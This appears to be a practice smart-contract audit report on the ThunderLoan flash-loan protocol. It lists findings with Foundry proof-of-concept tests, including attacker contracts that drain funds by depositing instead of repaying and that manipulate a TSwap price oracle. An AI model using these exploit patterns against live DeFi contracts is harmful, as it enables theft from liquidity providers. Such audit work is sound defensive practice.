### [S-#] TITLE (Root Cause + Impact)
**Description:**

**Impact:**

**Proof of Concept:**

**Recommended Mitigation:**

# High

### [H-1] Erroneous `ThunderLoan::updateExchangeRate` in the `deposit` function causes protocol to think it has more fees than it really does, which blocks redemption and incorrectly sets the fee.

**Description:** In ThunderLoan system, the `exchangeRate` is responsible for calculating the exchange rate b/w assetTokens and underlaying tokens, In a way, it's responsible for keeping track of how many fees to give to liquidity provider.

However, the `deposit` function, updates the rate, without collecting any fee!

```javascript
    function deposit(IERC20 token, uint256 amount) external revertIfZero(amount) revertIfNotAllowedToken(token) {
        AssetToken assetToken = s_tokenToAssetToken[token];
        uint256 exchangeRate = assetToken.getExchangeRate();
        uint256 mintAmount = (amount * assetToken.EXCHANGE_RATE_PRECISION()) / exchangeRate;
        emit Deposit(msg.sender, token, amount);
        assetToken.mint(msg.sender, mintAmount); 
@>      uint256 calculatedFee = getCalculatedFee(token, amount); 
@>      assetToken.updateExchangeRate(calculatedFee); 
        token.safeTransferFrom(msg.sender, address(assetToken), amount);
    }
```

**Impact:** There are several impact to this bug.

1. The `redeem` function is blocked, because the protocol thinks tokens is more than it has
2. Rewards are incorrectly calculated, leading to liquidity providers potentially getting way more or less than deserved.

**Proof of Concept:**

1. LP deposits
2. User takes out the flash loan.
3. It is now impossible for LP to redeem.

<details> 
    <summary>Proof of Code</summary>
Place the following into `ThunderLoanTest.t.sol`.

```javascript
        function testReedeemAfterLoan() public setAllowedToken hasDeposits{
        uint256 amountToBorrow = AMOUNT * 10;
        uint256 calculatedFee = thunderLoan.getCalculatedFee(tokenA, amountToBorrow);
        vm.startPrank(user);
        tokenA.mint(address(mockFlashLoanReceiver), calculatedFee);
        thunderLoan.flashloan(address(mockFlashLoanReceiver), tokenA, amountToBorrow, "");
        vm.stopPrank();

        uint256 amountToRedeem= type(uint256).max;
        vm.startPrank(liquidityProvider);
        thunderLoan.redeem(tokenA, amountToRedeem);
    }

```
</details>

**Recommended Mitigation:** Removed the incorrect updated excange rate lines of code from `ThunderLoan.sol::deposit`

```diff
    function deposit(IERC20 token, uint256 amount) external revertIfZero(amount) revertIfNotAllowedToken(token) {
        AssetToken assetToken = s_tokenToAssetToken[token];
        uint256 exchangeRate = assetToken.getExchangeRate();
        uint256 mintAmount = (amount * assetToken.EXCHANGE_RATE_PRECISION()) / exchangeRate;
        emit Deposit(msg.sender, token, amount);
        assetToken.mint(msg.sender, mintAmount); 
-        uint256 calculatedFee = getCalculatedFee(token, amount); 
-        assetToken.updateExchangeRate(calculatedFee); 
        token.safeTransferFrom(msg.sender, address(assetToken), amount);
    }
```

### [H-2] By calling a flashloan and then ThunderLoan::deposit instead of ThunderLoan::repay users can steal all funds from the protocol

**Description:** Attacker can take flash loan and can call deposit with fee instead of calling repay.
because protocol is just checking the starting and ending balance + fee.
if attacker deposit the flashloan amount + fee then attacker can redeem the Money with profit. 

**Impact:** attacker can steal all the Money from protocol by taking flashloan again and again.

**Proof of Concept:** 

<details> 
    <summary>use this test code inside `test::ThunderLoanTest.t.sol::ThunderLoanTest`</summary>

```javascript
        function testUseDepositInsteadOfRepayToStealFunds() public setAllowedToken hasDeposits{
        vm.startPrank(user);
        uint256 amountToBorrow= 50e18;
        uint256 fee= thunderLoan.getCalculatedFee(tokenA, amountToBorrow);
        DepositOverRepay dor= new DepositOverRepay(address(thunderLoan));
        tokenA.mint(address(dor), fee);
        thunderLoan.flashloan(address(dor), IERC20(tokenA), amountToBorrow, "");
        dor.redeemMoney();
        vm.stopPrank();

        assert(tokenA.balanceOf(address(dor)) > 50e18 + fee);
    }

```
</details> 


<details> 
    <summary>place this test code outside `test::ThunderLoanTest.t.sol::ThunderLoanTest`</summary>

```javascript
        contract DepositOverRepay is IFlashLoanReceiver {
    ThunderLoan public thunderLoan;
    AssetToken assetToken;
    IERC20 s_token;
    constructor(address _thunderLoan) {
        thunderLoan = ThunderLoan(_thunderLoan);        
    }

    function executeOperation(
        address token,
        uint256 amount,
        uint256 fee,
        address /* initiator */,
        bytes calldata /* params */
    )
        external
        returns (bool){
            s_token= IERC20(token);
            assetToken= thunderLoan.getAssetFromToken(IERC20(token));
            IERC20(token).approve(address(thunderLoan), amount+fee);
            thunderLoan.deposit(IERC20(token), amount + fee);
            return true;
        }

    function redeemMoney() public{
        uint256 amount= assetToken.balanceOf(address(this));
        thunderLoan.redeem(s_token, amount);
    }
}

```
</details> 

**Recommended Mitigation:** try to change some code.
user must be forced to rapay the flashloan using `ThunderLoan::repay` function.

### [H-3] Mixing up variable location causes storage collision is `ThunderLoan::s_flashLoanFee` and `ThunderLoan::s_currentlyFLashLoaning`

**Description:** `ThunderLoan.sol` has two variable in the follwing order.
```javascript
    uint256 private s_feePrecision;
    uint256 private s_flashLoanFee; 
```

However, the upgraded contract `ThunderLoanUpgraded.sol` has them in a different order:

```javascript
uint256 private s_flashLoanFee;
uint256 public constant FEE_PRECISION = 1e18;
```

Due to how solidity storage works, after the upgrade the `s_flashLoanFee` will have the value of `s_feePricision`, you cannot adjust the position of storage variable. and removing variable form constant variable, breaks the storage location as well.

**Impact:** After the upgrade `s_flashLoanFee` has the value of `s_feePricision`,
This means that user who take out the flashloan right after an upgrade will be charged the wring fee.

More importantly, the `s_currentFloanLoaning` mapping with storage slot.

**Proof of Concept:** 
<details>
<summary>POC</summary>

place the following code into `ThunderLoanTest.t.sol`

```javascript
import { ThunderLoanUpgraded } from "../../src/upgradedProtocol/ThunderLoanUpgraded.sol";
.
.
.
function testUpgradeBreaks() public setAllowedToken {
        uint256 feeBeforeUpgrade= thunderLoan.getFee(); //slot3
        bool slot4BeforeUpgrade= thunderLoan.isCurrentlyFlashLoaning(IERC20(tokenA));
        vm.startPrank(thunderLoan.owner());
        ThunderLoanUpgraded upgraded= new ThunderLoanUpgraded();
        thunderLoan.upgradeToAndCall(address(upgraded), "");
        uint256 feeAfterUpgrade= thunderLoan.getFee(); // slot2
        bool slot4AfterUpgrade= thunderLoan.isCurrentlyFlashLoaning(IERC20(tokenA));
        vm.stopPrank();

        console.log("Fee Before", feeBeforeUpgrade);
        console.log("Fee Before", feeAfterUpgrade);
        assert(feeBeforeUpgrade != feeAfterUpgrade);

        console.log("slot3Before", slot4BeforeUpgrade);
        console.log("slot3After", slot4AfterUpgrade);
    }
```

You can also see the storage layout difference by running `forge inspect ThunderLoan storage` and `forge inspect ThunderLoanUpgraded storage`
</details>

**Recommended Mitigation:** if you must remove the storage variable, leave it as blank as to not mess up the storage slots.

```diff
- uint256 private s_flashLoanFee;
-  uint256 public constant FEE_PRECISION = 1e18;
+ uint256 private s_blank;
+ uint256 private s_flashLoanFee;
+ uint256 public constant FEE_PRECISION = 1e18;
```

# Medium
### [M-2] Using TSwap as price oracle leads to price and oracle manipulation attacks

**Description:** The TSwap protocol is a constant product formula based AMM (automated market maker). The price of a token is determined by how many reserves are on either side of the pool. Because of this, it is easy for malicious users to manipulate the price of a token by buying or selling a large amount of the token in the same transaction, essentially ignoring protocol fees.

**Impact:** Liquidity providers will drastically reduced fees for providing liquidity.

**Proof of Concept:**
The following all happens in 1 transaction.

1. User takes a flash loan from ThunderLoan for 1000 tokenA. They are charged the original fee fee1.During the flash loan, they do the following:
    1. User sells 1000 tokenA, tanking the price. 
    2. Instead of repaying right away, the user takes out another flash loan for another 1000 tokenA.
        1. Due to the fact that the way ThunderLoan calculates price based on the TSwapPool this second flash loan is substantially cheaper.

```javascript
    function getPriceInWeth(address token) public view returns (uint256) {
        address swapPoolOfToken = IPoolFactory(s_poolFactory).getPool(token);
@>      return ITSwapPool(swapPoolOfToken).getPriceOfOnePoolTokenInWeth();
    }
```
3. The user then repays the first flash loan, and then repays the second flash loan.

<details> 
    <summary>Add this code inside test::ThunderLoanTest.t.sol::ThunderLoanTest</summary>

```javascript
    function testOracleManipulation() public {
        thunderLoan= new ThunderLoan();
        tokenA= new ERC20Mock();
        proxy= new ERC1967Proxy(address(thunderLoan), "");
        BuffMockPoolFactory pf= new BuffMockPoolFactory(address(weth));

        // 1. creating pool btw WETH and tokenA
        address tswapPool = pf.createPool(address(tokenA));
        thunderLoan= ThunderLoan(address(proxy));
        thunderLoan.initialize(address(pf));

        // 2. Fund TSwap
        vm.startPrank(liquidityProvider);
        tokenA.mint(liquidityProvider, 100e18);
        tokenA.approve(address(tswapPool), 100e18);
        weth.mint(liquidityProvider, 100e18);
        weth.approve(address(tswapPool), 100e18);
        BuffMockTSwap(tswapPool).deposit(100e18, 100e18, 100e18,block.timestamp);
        vm.stopPrank();

        // 3. Now Fund ThunderLoan
        // --> setAllowedToken
        vm.prank(thunderLoan.owner());
        thunderLoan.setAllowedToken(IERC20(tokenA), true);
        // --> deposit to ThunderLoan
        vm.startPrank(liquidityProvider);
        tokenA.mint(liquidityProvider, 1000e18);
        tokenA.approve(address(thunderLoan), 1000e18);
        thunderLoan.deposit(IERC20(tokenA), 1000e18);
        vm.stopPrank();

        uint256 normalFeeCost= thunderLoan.getCalculatedFee(IERC20(tokenA), 100e18);
        console.log("Normal Fee Cost for 100 tokenA:", normalFeeCost); 

        uint256 amountToBorrow = 50e18;
        MaliciousFlashLoanReceiver flr= new MaliciousFlashLoanReceiver(tswapPool, address(thunderLoan), address(thunderLoan.getAssetFromToken(IERC20(tokenA))));

        vm.startPrank(user);
        tokenA.mint(address(flr), 100e18);

        thunderLoan.flashloan(address(flr), IERC20(tokenA), amountToBorrow,"");
        vm.stopPrank();

        uint256 attackFee= flr.feeOne() + flr.feeTwo();
        console.log("Attack Fee Cost for 50 tokenA twice:", attackFee); 
        assert(attackFee < normalFeeCost);
    }

```  
</details>

<details> 
    <summary>Add this code outside test::ThunderLoanTest.t.sol::ThunderLoanTest</summary>

```javascript

    contract MaliciousFlashLoanReceiver is IFlashLoanReceiver {
    ThunderLoan public thunderLoan;
    address repayAddress;
    BuffMockTSwap public tswapPool;
    bool public attacked;
    uint256 public feeOne;
    uint256 public feeTwo;

    constructor(address _tswapPool, address _thunderLoan,  address _repayAddress) {
        tswapPool = BuffMockTSwap(_tswapPool);
        thunderLoan = ThunderLoan(_thunderLoan);
        repayAddress = _repayAddress;
        
    }

    function executeOperation(
        address token,
        uint256 amount,
        uint256 fee,
        address /* initiator */,
        bytes calldata /* params */
    )
        external
        returns (bool){
            if(!attacked){
                feeOne=fee;
                attacked=true;
                uint256 wethBought= tswapPool.getOutputAmountBasedOnInput(50e18, 100e18, 100e18);
                IERC20(token).approve(address(tswapPool), 50e18);
                tswapPool.swapPoolTokenForWethBasedOnInputPoolToken(50e18, wethBought, block.timestamp);

                // we call a second flasloan
                thunderLoan.flashloan(address(this), IERC20(token), amount, "");
                // repay
                /* IERC20(token).approve(address(thunderLoan), amount + fee);
                thunderLoan.repay(IERC20(token), amount + fee); */

                IERC20(token).transfer(address(repayAddress), amount + fee);
            }else{
                feeTwo=fee;
                //repay
                /* IERC20(token).approve(address(thunderLoan), amount + fee);
                thunderLoan.repay(IERC20(token), amount + fee); */
                IERC20(token).transfer(address(repayAddress), amount + fee);
                
            }

            return true;
        }
}
```  
</details>

**Recommended Mitigation:** Consider using a different price oracle mechanism, like a Chainlink price feed with a Uniswap TWAP fallback oracle.


hekko
hi
hhh